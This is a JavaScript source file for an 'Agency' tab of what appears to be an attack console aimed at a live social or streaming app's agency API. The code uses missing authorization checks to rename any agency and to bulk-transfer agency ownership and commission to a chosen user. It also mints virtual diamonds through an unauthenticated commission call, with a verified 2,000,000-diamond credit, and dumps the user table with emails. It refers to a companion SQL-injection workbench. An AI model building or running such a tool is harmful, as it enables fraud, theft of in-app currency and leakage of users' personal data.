/* ============================================================
   Agency tab — agency.php / agency_manager.php
   Verified: update is unauthenticated (rename/country/logo of any agency);
   delete / remove_member require staff (403). get_all_users leaks the user table.
   ============================================================ */

function agView() {
  return `
  <div class="view" id="view_agency">
    <h2>Agency management</h2>
    <p class="sub"><code>agency_manager.php</code> mixes guarded and unguarded actions. <b>update</b> needs no staff role;
    <b>delete</b> / <b>remove_member</b> return <code>403 Staff role required</code>; there is no self "leave" action at all.</p>

    <div class="cards">
      <div class="card">
        <h3><span class="card-title-left">Read agency</span> <span class="chip info">static token</span></h3>
        <div class="row">
          <div><label>user_id</label><input id="ag_uid" value="90099450"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button onclick="agRead()">Read my agency</button>
          <button class="secondary" onclick="agMembers()">Members</button>
        </div>
        ${outH('ag_read')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Find agency id by user_id</span> <span class="chip accent">lookup</span></h3>
        <p class="desc">Resolves a user to their agency using <code>agency.php</code>. One id, or a comma-separated list for a quick sweep.</p>
        <div class="row">
          <div><label>user_id (or 90099450,70036713)</label><input id="ag_find_uid" value="90099450"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button onclick="agFindOne()">Find agency</button>
          <button class="secondary" onclick="agFindBulk()">Lookup all (comma list)</button>
        </div>
        ${outH('ag_find')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Agency directory — select &amp; move</span> <span class="chip info">get_all_agencies.php</span></h3>
        <p class="desc">Three different numbers: <code>agency.php?user_id=</code> returns one <b>own</b> agency;
        <code>get_all_agencies.php?user_id=</code> lists agencies <b>created by</b> that user (Hayyam: 22); the
        ranking's <b>Agencies</b> column for a manager is the <b>country-wide</b> total (Pakistan 775, Bangladesh 327).
        Load all 1,231, or load only the creator's agencies, then filter and tick the rows to move. Owner filter uses
        the internal numeric user id.</p>
        <div class="row">
          <div><label>Search name / code / owner</label><input id="agd_search" placeholder="Hayyam, 42796883, jaffer" oninput="agdRender()"></div>
          <div><label>Country</label><select id="agd_country" onchange="agdRender()"><option value="all">all</option></select></div>
          <div><label>Owner user_id (table filter)</label><input id="agd_owner" placeholder="70015641" oninput="agdRender()"></div>
        </div>
        <div class="row">
          <div><label>Created by user_id (server filter)</label><input id="agd_creator" placeholder="10039960"></div>
          <div style="display:flex;align-items:flex-end;">
            <button class="secondary" onclick="agdLoadCreator()">Load created by</button>
          </div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:center;">
          <button onclick="agdLoad('')">Load all agencies</button>
          <button class="secondary" onclick="agdSelectAll(true)">Select all filtered</button>
          <button class="secondary" onclick="agdSelectAll(false)">Clear selection</button>
          <span class="desc small" id="agd_count">Not loaded.</span>
        </div>
        <div id="agd_list" class="out"><span class="log">Click Load directory to fetch the agency table.</span></div>
        <hr>
        <div class="row">
          <div><label>Target owner user_id</label><input id="agd_target" placeholder="60080090"></div>
          <div><label>Selected</label><input id="agd_selected" value="0" readonly></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;align-items:center;">
          <label style="display:inline-flex;gap:6px;align-items:center;margin:0;font-size:12px;"><input type="checkbox" id="agd_dry" checked style="width:auto;margin:0;"> dry run</label>
          <button class="danger" onclick="agdMove()">Move selected</button>
        </div>
        <p class="desc small">Max 100 selected per run. Live moves change ownership and the 12% commission recipient;
        the ranking creator stays unless the endpoint accepts the optional creator. The server reads each agency first,
        so its existing logo and country are preserved.</p>
        ${outH('agd_move')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Agent commission — diamond payout</span> <span class="chip err">NO AUTH · MINTS</span></h3>
        <p class="desc"><code>action=collect_agent_commission</code> credits the agency owner's diamond balance without any staff
        role or owner session. Verified: one call credited <b>2,000,000 diamonds</b> and wrote a row to
        <code>agency_commission_collections</code>. Diamonds can then be exchanged 2:1 to gold.</p>
        <div class="usage" style="font-size:12px;">
          <b>How to use</b><br>
          1. <b>Read agency</b> above (fills agency_id and user_id).<br>
          2. <b>Preview commission</b> — read-only; shows host_diamonds / commission / would-credit.<br>
          3. <b>Collect commission</b> — actually credits the diamonds (asks for confirmation, shows before/after balance).
        </div>
        <div class="row">
          <div><label>agency_id</label><input id="cm_agency" value="1141"></div>
          <div><label>owner user_id</label><input id="cm_user" value="90099450"></div>
          <div><label>admin_id (decoration)</label><input id="cm_admin" value="1"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="secondary" onclick="agCommissionPreview()">Preview commission</button>
          <button class="danger" onclick="agCommissionCollect()">Collect commission</button>
          <button class="secondary" onclick="agBalance()">Show balance</button>
        </div>
        ${outH('ag_cm')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Update agency</span> <span class="chip err">no staff check</span></h3>
        <p class="desc">Requires <code>agency_id</code>, <code>agency_name</code>, <code>user_id</code>. Optional: <code>country</code>, <code>logo_url</code>.
        <code>status</code>/<code>is_active</code> are accepted but silently ignored (no such columns).</p>
        <div class="row">
          <div><label>agency_id</label><input id="ag_id" value="1141"></div>
          <div><label>agency_name</label><input id="ag_name" value="Lafanga"></div>
          <div><label>owner user_id</label><input id="ag_owner" value="90099450"></div>
        </div>
        <div class="row">
          <div><label>country</label><input id="ag_country" value="Pakistan"></div>
          <div><label>logo_url</label><input id="ag_logo" value=""></div>
        </div>
        <button class="danger" onclick="agUpdate()">Update agency</button>
        ${outH('ag_upd')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Bulk agency move</span> <span class="chip err">no staff check</span></h3>
        <p class="desc">Move ownership of one or many agencies to a target user. Paste one agency per line:
        <code>id|name|country|logo_url</code>. Dry run is on by default. The owner change moves the 12% agency
        commission/ownership; the official ranking creator may remain. Send the optional creator fields only if
        you want to test whether the endpoint accepts them.</p>
        <div class="row">
          <div><label>Source user_id (load own agency)</label><input id="bulk_source" value="60080090"></div>
          <div><label>Target owner user_id</label><input id="bulk_target" value="60080090"></div>
          <div><label>New creator (optional)</label><input id="bulk_creator_id" placeholder="created_by_admin_id"></div>
        </div>
        <textarea id="bulk_lines" rows="5" placeholder="1141|Lafanga|Pakistan|https://..."></textarea>
        <div class="inline" style="display:flex;gap:8px;flex-wrap:wrap;align-items:center;">
          <button class="secondary" onclick="agBulkLoadSource()">Load source agency</button>
          <label style="display:inline-flex;gap:6px;align-items:center;margin:0;font-size:12px;"><input type="checkbox" id="bulk_dry" checked style="width:auto;margin:0;"> dry run</label>
          <label style="display:inline-flex;gap:6px;align-items:center;margin:0;font-size:12px;"><input type="checkbox" id="bulk_change_creator" style="width:auto;margin:0;"> send creator</label>
          <button class="danger" onclick="agBulkMove()">Move agencies</button>
        </div>
        <p class="desc small">All agencies for a source: run in the SQLi Workbench:
        <code>SELECT id, agency_name, country FROM agencies WHERE user_id=&lt;source&gt; OR created_by_admin_id=&lt;source&gt;;</code>
        then paste <code>id|name|country</code> lines here.</p>
        ${outH('bulk_move')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Bulk commission collect</span> <span class="chip err">NO AUTH · MINTS</span></h3>
        <p class="desc">Paste <code>agency_id|owner_user_id</code> per line. Dry run previews; live collect credits the
        owner’s diamonds. Use after moving the agency owner if the target should receive the commission.</p>
        <textarea id="bulk_collect_lines" rows="5" placeholder="1141|60080090"></textarea>
        <div class="inline" style="display:flex;gap:8px;flex-wrap:wrap;align-items:center;">
          <label style="display:inline-flex;gap:6px;align-items:center;margin:0;font-size:12px;"><input type="checkbox" id="bulk_collect_dry" checked style="width:auto;margin:0;"> dry run</label>
          <button class="secondary" onclick="agBulkCollect(true)">Preview all</button>
          <button class="danger" onclick="agBulkCollect(false)">Collect all</button>
        </div>
        ${outH('bulk_collect')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">Try delete / remove member</span> <span class="chip warn">staff gate</span></h3>
        <p class="desc">Both are expected to answer <b>403 Staff role required</b> — this is the proof that removal
        cannot be done without staff. That is also why an owner cannot leave their own agency.</p>
        <div class="row">
          <div><label>agency_id</label><input id="ag_del_id" value="1141"></div>
          <div><label>member user_id</label><input id="ag_del_uid" value="90099450"></div>
          <div><label>admin_id (try 1)</label><input id="ag_admin" value="1"></div>
        </div>
        <div style="display:flex;gap:8px;flex-wrap:wrap;">
          <button class="secondary" onclick="agDelete()">Try delete agency</button>
          <button class="secondary" onclick="agRemoveMember()">Try remove member</button>
        </div>
        ${outH('ag_del')}
      </div>

      <div class="card">
        <h3><span class="card-title-left">User leak in same API</span> <span class="chip err">no auth needed</span></h3>
        <p class="desc"><code>action=get_all_users</code> returns thousands of users (id, username, email, country)
        without any staff role. The list is truncated in the view.</p>
        <div class="row"><div><label>agency_id (param)</label><input id="ag_leak_id" value="1141"></div></div>
        <button class="secondary" onclick="agLeakUsers()">Fetch user list</button>
        ${outH('ag_leak')}
      </div>
    </div>
  </div>`;
}

function agMount() {
  if (document.getElementById('view_agency')) return;
  const bar = document.getElementById('tabbar');
  const views = document.getElementById('views');
  if (!bar || !views || !document.getElementById('view_sql')) return;
  views.insertAdjacentHTML('beforeend', agView());
  const b = document.createElement('button');
  b.className = 'tab';
  b.dataset.tab = 'agency';
  b.textContent = '🏷️ Agency';
  b.onclick = () => switchTab('agency');
  bar.appendChild(b);
}

function agOut(id, res, note) {
  renderApiResponse(id, res, { note: note || '' });
}

async function agCall(path, body) {
  const r = await fetch('/api/proxy', {
    method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ path, method: 'POST', auth: 'static', body }),
  });
  const raw = await r.text();
  let parsed = raw; try { parsed = JSON.parse(raw); } catch (e) {}
  return { status: r.status, ok: r.ok, raw, body: parsed };
}

async function agRead() {
  const uid = (document.getElementById('ag_uid') || {}).value || '';
  const res = await agResolveInternal(uid);
  const r = await agCall('agency.php', 'user_id=' + encodeURIComponent(res.internal));
  if (r.body && r.body.agency) {
    const a = r.body.agency;
    const set = (id, v) => { const el = document.getElementById(id); if (el) el.value = v; };
    set('ag_id', a.id); set('ag_name', a.agency_name || ''); set('ag_owner', a.user_id || '');
    set('ag_country', a.country || ''); set('ag_del_id', a.id); set('ag_leak_id', a.id);
    set('cm_agency', a.id); set('cm_user', uid);
  }
  agOut('ag_read', r, r.body && r.body.agency ? r.body.agency.agency_name + ' · #' + r.body.agency.id : '');
}

async function agMembers() {
  const id = (document.getElementById('ag_id') || {}).value || '';
  agOut('ag_read', await agCall('agency_manager.php', 'action=get_members&agency_id=' + encodeURIComponent(id)), 'members');
}

async function agUpdate() {
  const body = [
    'action=update',
    'agency_id=' + encodeURIComponent((document.getElementById('ag_id') || {}).value || ''),
    'agency_name=' + encodeURIComponent((document.getElementById('ag_name') || {}).value || ''),
    'user_id=' + encodeURIComponent((document.getElementById('ag_owner') || {}).value || ''),
    'country=' + encodeURIComponent((document.getElementById('ag_country') || {}).value || ''),
    'logo_url=' + encodeURIComponent((document.getElementById('ag_logo') || {}).value || ''),
  ].join('&');
  agOut('ag_upd', await agCall('agency_manager.php', body), 'update (no staff role)');
}

async function agResolveInternal(uid) {
  // unique_user_id (e.g. 90099450) -> internal users.id, because agency.php matches the internal id
  try {
    const r = await fetch('/api/proxy', { method:'POST', headers:{'content-type':'application/json'},
      body: JSON.stringify({ path:'get_user_details.php?user_id=' + encodeURIComponent(uid), method:'GET', auth:'static' }) });
    const raw = await r.text();
    const d = JSON.parse(raw);
    if (d && d.user) return { internal: d.user.id, unique: d.user.unique_user_id, user: d.user };
  } catch (e) {}
  return { internal: uid, unique: uid, user: null };
}

async function agLookup(uid) {
  const res = await agResolveInternal(uid);
  const r = await agCall('agency.php', 'user_id=' + encodeURIComponent(res.internal));
  return { uid, internal: res.internal, agency: (r.body && r.body.agency) || null, raw: r.raw, status: r.status };
}

function agAgencyRow(x) {
  if (!x.agency) {
    const noAgency = /Missing agency_name|new record/i.test(x.raw || '');
    return '<tr><td>' + esc(x.uid) + (x.internal && String(x.internal) !== String(x.uid) ? ' <span class="chip info">int ' + esc(x.internal) + '</span>' : '') +
      '</td><td colspan="6"><span class="chip info">no agency</span> ' +
      (noAgency ? '<span class="desc">user has no agency on this domain</span>' : esc((x.raw || '').slice(0, 120))) + '</td></tr>';
  }
  const a = x.agency;
  return '<tr><td>' + esc(x.uid) + (x.internal && String(x.internal) !== String(x.uid) ? ' <span class="chip info">int ' + esc(x.internal) + '</span>' : '') + '</td><td><b>' + esc(a.id) + '</b></td><td>' + esc(a.agency_name || '') +
    '</td><td>' + esc(a.agency_code || '') + '</td><td>' + esc(a.country || '') + '</td><td>' +
    esc(a.created_by_admin_id || '') + ' (' + esc(a.created_by_role || '') + ')</td><td>' + esc(a.created_at || '') + '</td></tr>';
}

async function agFindOne() {
  const uid = (document.getElementById('ag_find_uid') || {}).value || '';
  agOut('ag_find', { status: 200, raw: 'Looking up ' + uid + '…', body: null });
  const x = await agLookup(uid.trim());
  if (x.agency) {
    const set = (id, v) => { const el = document.getElementById(id); if (el) el.value = v; };
    set('ag_id', x.agency.id); set('ag_name', x.agency.agency_name || ''); set('ag_owner', x.agency.user_id || '');
    set('ag_country', x.agency.country || ''); set('ag_del_id', x.agency.id);
    set('cm_agency', x.agency.id); set('cm_user', uid);
  }
  const el = document.getElementById('out_ag_find');
  el.innerHTML = '<div class="status ' + (x.agency ? 'ok' : 'warn') + '"><span class="dot"></span>HTTP ' + x.status +
    (x.agency ? ' — agency ' + esc(x.agency.id) : ' — no agency') + '</div>' +
    '<table class="table"><thead><tr><th>user_id</th><th>agency_id</th><th>name</th><th>code</th><th>country</th><th>created by</th><th>created</th></tr></thead><tbody>' +
    agAgencyRow(x) + '</tbody></table>';
}

async function agFindBulk() {
  const raw = (document.getElementById('ag_find_uid') || {}).value || '';
  const ids = raw.split(/[,\s]+/).map(s => s.trim()).filter(Boolean).slice(0, 25);
  if (!ids.length) { agOut('ag_find', { status: 400, raw: 'Enter at least one user_id', body: null }); return; }
  const el = document.getElementById('out_ag_find');
  el.innerHTML = '<div class="status info"><span class="dot"></span>Looking up ' + ids.length + ' users…</div>';
  const rows = [];
  for (const uid of ids) {
    const x = await agLookup(uid);
    rows.push(agAgencyRow(x));
  }
  el.innerHTML = '<div class="status ok"><span class="dot"></span>' + ids.length + ' user(s) resolved</div>' +
    '<table class="table"><thead><tr><th>user_id</th><th>agency_id</th><th>name</th><th>code</th><th>country</th><th>created by</th><th>created</th></tr></thead><tbody>' +
    rows.join('') + '</tbody></table>';
}

/* ---------- agency directory: filter, select, move ---------- */

const AGD = { rows: [], selected: new Set(), loading: false, loaded: false, creator: '' };

function agdVal(id) {
  const el = document.getElementById(id);
  return el ? String(el.value || '').trim() : '';
}

function agdNum(v) {
  const n = Number(v);
  return Number.isFinite(n) ? n.toLocaleString('en-US') : String(v == null ? '' : v);
}

function agdFiltered() {
  const term = agdVal('agd_search').toLowerCase();
  const country = agdVal('agd_country') || 'all';
  const owner = agdVal('agd_owner');
  return AGD.rows.filter(a => {
    if (country !== 'all' && String(a.country || '') !== country) return false;
    if (owner && String(a.owner_id || '') !== owner) return false;
    if (!term) return true;
    return [a.id, a.agency_name, a.agency_code, a.owner_name, a.owner_id]
      .some(v => String(v == null ? '' : v).toLowerCase().includes(term));
  });
}

function agdUpdateCount() {
  const rows = agdFiltered();
  const text = AGD.loaded
    ? rows.length + ' shown · ' + AGD.selected.size + ' selected · ' + AGD.rows.length +
      (AGD.creator ? ' created by ' + AGD.creator : ' total')
    : 'Not loaded.';
  const count = document.getElementById('agd_count');
  if (count) count.textContent = text;
  const sel = document.getElementById('agd_selected');
  if (sel) sel.value = String(AGD.selected.size);
}

function agdRender() {
  const box = document.getElementById('agd_list');
  if (!box) return;
  if (!AGD.loaded) {
    box.innerHTML = '<span class="log">Click Load directory to fetch the agency table.</span>';
    agdUpdateCount();
    return;
  }
  const rows = agdFiltered();
  if (!rows.length) {
    box.innerHTML = '<span class="desc">No agencies match these filters.</span>';
    agdUpdateCount();
    return;
  }
  box.innerHTML = '<div class="table-container" style="max-height:520px">' +
    '<table class="table"><thead><tr>' +
    '<th style="width:34px;"></th><th>ID</th><th>Agency</th><th>Code</th><th>Country</th>' +
    '<th>Owner</th><th>Members</th><th>Created</th>' +
    '</tr></thead><tbody>' +
    rows.map(a => {
      const id = String(a.id);
      const checked = AGD.selected.has(id) ? ' checked' : '';
      return '<tr>' +
        '<td><input type="checkbox" style="width:auto;margin:0;"' + checked +
          ' onchange="agdToggle(' + Number(id) + ', this.checked)" aria-label="Select agency ' + esc(id) + '"></td>' +
        '<td><b>' + esc(id) + '</b></td>' +
        '<td><b>' + esc(a.agency_name || '') + '</b></td>' +
        '<td>' + esc(a.agency_code || '-') + '</td>' +
        '<td>' + esc(a.country || '-') + '</td>' +
        '<td>' + esc(a.owner_name || '-') + '<div class="desc small">' + esc(a.owner_id || '') + '</div></td>' +
        '<td>' + esc(agdNum(a.member_count != null ? a.member_count : a.members_count || 0)) + '</td>' +
        '<td class="desc small">' + esc(String(a.created_at || '').slice(0, 10)) + '</td>' +
        '</tr>';
    }).join('') + '</tbody></table></div>';
  agdUpdateCount();
}

async function agdLoad(creatorId) {
  if (AGD.loading) return;
  const creator = String(creatorId || '').trim();
  if (creator && !/^\d{3,}$/.test(creator)) { showToast('Creator must be an internal numeric user_id'); return; }
  const box = document.getElementById('agd_list');
  if (!box) return;
  AGD.loading = true;
  box.innerHTML = '<span class="log">' + (creator ? 'Loading agencies created by ' + esc(creator) + '…' : 'Loading all agencies…') + '</span>';
  try {
    const r = await fetch('/api/agencies' + (creator ? '?user_id=' + encodeURIComponent(creator) : ''));
    const d = await r.json();
    const rows = Array.isArray(d.agencies) ? d.agencies : [];
    if (!r.ok) throw new Error(d.message || ('HTTP ' + r.status));
    AGD.rows = rows;
    AGD.loaded = true;
    AGD.creator = creator;
    AGD.selected = new Set([...AGD.selected].filter(id => rows.some(a => String(a.id) === id)));

    const creatorInput = document.getElementById('agd_creator');
    if (creatorInput) creatorInput.value = creator;

    const countries = [...new Set(rows.map(a => String(a.country || '')).filter(Boolean))].sort();
    const select = document.getElementById('agd_country');
    if (select) {
      const current = select.value || 'all';
      select.innerHTML = '<option value="all">all</option>' +
        countries.map(c => '<option value="' + esc(c) + '">' + esc(c) + '</option>').join('');
      select.value = countries.includes(current) ? current : 'all';
    }
    agdRender();
    showToast('Loaded ' + rows.length + ' agencies' + (creator ? ' created by ' + creator : ''));
  } catch (e) {
    AGD.loaded = false;
    box.innerHTML = '<div class="status err"><span class="dot"></span>' + esc(e.message || String(e)) + '</div>';
    agdUpdateCount();
  } finally {
    AGD.loading = false;
  }
}

function agdLoadCreator() {
  const creator = agdVal('agd_creator');
  if (!/^\d{3,}$/.test(creator)) { showToast('Enter the internal numeric creator user_id'); return; }
  agdLoad(creator);
}

function agdToggle(id, on) {
  if (on) AGD.selected.add(String(id));
  else AGD.selected.delete(String(id));
  agdUpdateCount();
}

function agdSelectAll(on) {
  if (!AGD.loaded) { showToast('Load the directory first'); return; }
  if (on) agdFiltered().forEach(a => AGD.selected.add(String(a.id)));
  else AGD.selected.clear();
  agdRender();
}

async function agdMove() {
  if (!AGD.loaded) { showToast('Load the directory first'); return; }
  const target = agdVal('agd_target');
  if (!/^\d{3,}$/.test(target)) { showToast('Target owner must be an internal numeric user_id'); return; }
  const chosen = AGD.rows.filter(a => AGD.selected.has(String(a.id)));
  if (!chosen.length) { showToast('Tick at least one agency'); return; }
  if (chosen.length > 100) {
    showToast('Select at most 100 agencies per run — narrow the filter');
    agBulkRender('out_agd_move', {
      ok: false,
      dryRun: !!(document.getElementById('agd_dry') || {}).checked,
      error: chosen.length + ' selected. The move endpoint caps at 100 per run; narrow the filter and repeat.',
      results: [],
    }, 'move');
    return;
  }

  const dry = !!(document.getElementById('agd_dry') || {}).checked;
  if (!dry && !confirm('LIVE move ' + chosen.length + ' selected agency(s) to owner ' + target +
    '?\n\nThis changes ownership and the 12% commission recipient. Continue?')) return;

  const agencies = chosen.map(a => ({ id: String(a.id), name: a.agency_name || '', country: a.country || '' }));
  try {
    const r = await fetch('/api/agency/bulk-move', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({
        agencies,
        targetUserId: target,
        dryRun: dry,
        confirm: dry ? '' : 'MOVE',
      }),
    });
    const d = await r.json();
    agBulkRender('out_agd_move', d, 'move');
    showToast(dry ? 'Dry run complete' : 'Move complete');
    if (!dry) agdLoad(AGD.creator);
  } catch (e) {
    agBulkRender('out_agd_move', { ok: false, error: String(e), results: [] }, 'move');
  }
}

async function agBalanceOf(uid) {
  const r = await fetch('/api/proxy', { method:'POST', headers:{'content-type':'application/json'},
    body: JSON.stringify({ path:'User_Coins_Balance_API.php?user_id=' + encodeURIComponent(uid), method:'GET', auth:'none' }) });
  const raw = await r.text();
  let d = {}; try { d = JSON.parse(raw); } catch (e) {}
  return d.data || {};
}

async function agBalance() {
  const uid = (document.getElementById('cm_user') || {}).value || '';
  const d = await agBalanceOf(uid);
  agOut('ag_cm', { status: 200, raw: JSON.stringify(d, null, 2), body: d }, 'gold ' + (d.gold_coins ?? '?') + ' / diamonds ' + (d.diamond_coins ?? '?'));
}

async function agCommissionPreview() {
  const entered = (document.getElementById('cm_user') || {}).value || '';
  const res = await agResolveInternal(entered);
  const body = [
    'action=preview_agent_commission',
    'agency_id=' + encodeURIComponent((document.getElementById('cm_agency') || {}).value || ''),
    'user_id=' + encodeURIComponent(res.internal),
    'admin_id=' + encodeURIComponent((document.getElementById('cm_admin') || {}).value || ''),
  ].join('&');
  agOut('ag_cm', await agCall('agency_manager.php', body), 'preview (read-only)');
}

async function agCommissionCollect() {
  const uid = (document.getElementById('cm_user') || {}).value || '';
  if (!confirm('This really credits agent commission diamonds to user ' + uid + '. Continue?')) return;
  const res = await agResolveInternal(uid);
  const before = await agBalanceOf(uid);
  const body = [
    'action=collect_agent_commission',
    'agency_id=' + encodeURIComponent((document.getElementById('cm_agency') || {}).value || ''),
    'user_id=' + encodeURIComponent(res.internal),
    'admin_id=' + encodeURIComponent((document.getElementById('cm_admin') || {}).value || ''),
  ].join('&');
  const r = await agCall('agency_manager.php', body);
  const after = await agBalanceOf(uid);
  const dg = (Number(after.gold_coins) || 0) - (Number(before.gold_coins) || 0);
  const dd = (Number(after.diamond_coins) || 0) - (Number(before.diamond_coins) || 0);
  agOut('ag_cm', r, 'collected — diamonds ' + (before.diamond_coins ?? '?') + ' → ' + (after.diamond_coins ?? '?') + ' (Δ ' + dd + '), gold Δ ' + dg);
}

async function agDelete() {
  const body = [
    'action=delete',
    'agency_id=' + encodeURIComponent((document.getElementById('ag_del_id') || {}).value || ''),
    'user_id=' + encodeURIComponent((document.getElementById('ag_del_uid') || {}).value || ''),
    'admin_id=' + encodeURIComponent((document.getElementById('ag_admin') || {}).value || ''),
  ].join('&');
  agOut('ag_del', await agCall('agency_manager.php', body), 'delete (expect 403)');
}

async function agRemoveMember() {
  const body = [
    'action=remove_member',
    'agency_id=' + encodeURIComponent((document.getElementById('ag_del_id') || {}).value || ''),
    'user_id=' + encodeURIComponent((document.getElementById('ag_del_uid') || {}).value || ''),
    'admin_id=' + encodeURIComponent((document.getElementById('ag_admin') || {}).value || ''),
  ].join('&');
  agOut('ag_del', await agCall('agency_manager.php', body), 'remove_member (expect 403)');
}

async function agLeakUsers() {
  const id = (document.getElementById('ag_leak_id') || {}).value || '';
  const r = await agCall('agency_manager.php', 'action=get_all_users&agency_id=' + encodeURIComponent(id));
  const total = r.body && r.body.data ? r.body.data.total_users : null;
  agOut('ag_leak', r, total !== null ? total + ' users returned' : '');
}

/* ---------- bulk agency operations ---------- */

function agBulkRender(outId, d, kind) {
  const el = document.getElementById(outId);
  if (!el) return;
  const rows = d.results || [];
  const ok = rows.filter(r => r.dryRun || r.ok).length;
  const head = kind === 'move' ? 'Agency → target' : 'Agency / owner';
  el.innerHTML =
    '<div class="status ' + (d.ok === false ? 'err' : 'ok') + '"><span class="dot"></span>' +
      (d.dryRun ? 'DRY RUN' : 'LIVE') + ' · ' + rows.length + ' item(s) · ' + ok + ' successful</div>' +
    (d.error ? '<div class="desc" style="color:var(--err)">' + esc(d.error) + '</div>' : '') +
    '<div class="table-container" style="max-height:320px;margin-top:8px"><table class="table"><thead><tr>' +
      '<th>#</th><th>' + esc(head) + '</th><th>Status</th><th>Result</th></tr></thead><tbody>' +
      rows.map((r, i) => {
        const body = r.body || {};
        const data = body.data || {};
        let detail = '';
        if (r.error) detail = r.error;
        else if (r.dryRun) {
          detail = (data.host_diamonds !== undefined || data.diamonds_credited !== undefined)
            ? 'preview · host ' + data.host_diamonds + ' · credited ' + data.diamonds_credited
            : 'no request sent';
        } else {
          detail = body.message || '';
          if (data.diamonds_credited !== undefined) detail += ' · credited ' + data.diamonds_credited;
          if (data.created_by_admin_id !== undefined) detail += ' · creator ' + data.created_by_admin_id;
          if (data.user_id !== undefined) detail += ' · owner ' + data.user_id;
        }
        return '<tr><td>' + (i + 1) + '</td><td><b>' + esc(String(r.id || '')) + '</b>' +
          (kind === 'move' ? ' → ' + esc(String(r.target || '')) : ' / ' + esc(String(r.owner || ''))) +
          '</td><td>' + esc(r.dryRun ? 'dry' : (r.ok ? 'ok' : 'fail')) + '</td>' +
          '<td class="desc small">' + esc(String(detail).slice(0, 300)) + '</td></tr>';
      }).join('') +
    '</tbody></table></div>';
}

async function agBulkLoadSource() {
  const uid = (document.getElementById('bulk_source') || {}).value || '';
  if (!uid) { showToast('Enter the source user_id'); return; }
  const r = await agCall('agency.php', 'user_id=' + encodeURIComponent(uid));
  const a = r.body && r.body.agency;
  if (!a) {
    showToast('No agency found for ' + uid);
    return;
  }
  const line = [a.id, a.agency_name, a.country, a.logo_url]
    .map(v => String(v == null ? '' : v).replace(/\|/g, ' '))
    .join('|');
  const ta = document.getElementById('bulk_lines');
  if (ta) ta.value = (ta.value.trim() ? ta.value.trim() + '\n' : '') + line;
  showToast('Loaded agency ' + a.id);
}

async function agBulkMove() {
  const target = (document.getElementById('bulk_target') || {}).value || '';
  if (!/^\d{3,}$/.test(target)) { showToast('Target owner must be a numeric user_id'); return; }
  const lines = (document.getElementById('bulk_lines') || {}).value || '';
  const agencies = lines.split(/\r?\n/).map(l => l.trim()).filter(Boolean).map(line => {
    const p = line.split('|').map(x => x.trim());
    return { id: p[0] || '', name: p[1] || '', country: p[2] || '', logo_url: p[3] || '' };
  }).filter(a => a.id);
  if (!agencies.length) { showToast('Paste at least one agency id|name'); return; }

  const dry = !!(document.getElementById('bulk_dry') || {}).checked;
  const changeCreator = !!(document.getElementById('bulk_change_creator') || {}).checked;
  const newCreator = (document.getElementById('bulk_creator_id') || {}).value || '';
  if (!dry && !confirm('LIVE move ' + agencies.length + ' agency(s) to owner ' + target + '?\n\nThis changes agency ownership and can move the 12% commission. Continue?')) return;

  try {
    const r = await fetch('/api/agency/bulk-move', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ agencies, targetUserId: target, dryRun: dry, confirm: dry ? '' : 'MOVE', changeCreator, newCreator }),
    });
    const d = await r.json();
    agBulkRender('out_bulk_move', d, 'move');
    showToast(dry ? 'Dry run complete' : 'Bulk move complete');
  } catch (e) {
    agBulkRender('out_bulk_move', { ok: false, error: String(e), results: [] }, 'move');
  }
}

async function agBulkCollect(preview) {
  const lines = (document.getElementById('bulk_collect_lines') || {}).value || '';
  const agencies = lines.split(/\r?\n/).map(l => l.trim()).filter(Boolean).map(line => {
    const p = line.split('|').map(x => x.trim());
    return { id: p[0] || '', owner: p[1] || '' };
  }).filter(a => a.id && a.owner);
  if (!agencies.length) { showToast('Paste at least one agency_id|owner_user_id'); return; }

  const dry = !!preview || !!(document.getElementById('bulk_collect_dry') || {}).checked;
  if (!dry && !confirm('LIVE collect commission for ' + agencies.length + ' agency(s)?\n\nThis mints diamonds to the owners and cannot be undone from here. Continue?')) return;

  try {
    const r = await fetch('/api/agency/bulk-collect', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ agencies, dryRun: dry, confirm: dry ? '' : 'COLLECT' }),
    });
    const d = await r.json();
    agBulkRender('out_bulk_collect', d, 'collect');
    showToast(dry ? 'Preview complete' : 'Collect complete');
  } catch (e) {
    agBulkRender('out_bulk_collect', { ok: false, error: String(e), results: [] }, 'collect');
  }
}

(function () {
  let ticks = 0;
  const t = setInterval(() => {
    try { if (document.getElementById('view_sql')) agMount(); } catch (e) {}
    if (++ticks > 100) clearInterval(t);
  }, 150);
})();
